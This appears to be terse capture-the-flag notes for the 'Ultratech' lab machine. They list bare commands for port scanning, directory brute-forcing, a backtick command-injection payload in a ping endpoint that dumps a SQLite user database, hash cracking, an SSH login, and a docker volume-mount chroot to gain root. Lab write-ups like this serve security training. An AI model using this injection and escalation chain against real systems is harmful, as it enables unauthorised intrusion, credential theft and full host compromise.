# Ultratech

nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.177.88

nmap -p80,22 -sCV -Pn 10.10.99.167 

gobuster dir -u [http://10.10.177.88:31331](http://10.10.177.88:31331/) -w /usr/share/wordlists/dirb/common.txt -t 15 -x php,html,txt -q

[http://10.10.177.88:8081/ping?ip=`cat utech.db.sqlite`](http://10.10.177.88:8081/ping?ip=%60cat%20utech.db.sqlite%60)

[https://crackstation.net/](https://crackstation.net/)

ssh r00t@10.10.177.88

docker run -v /:/mnt --rm -it bash chroot /mnt sh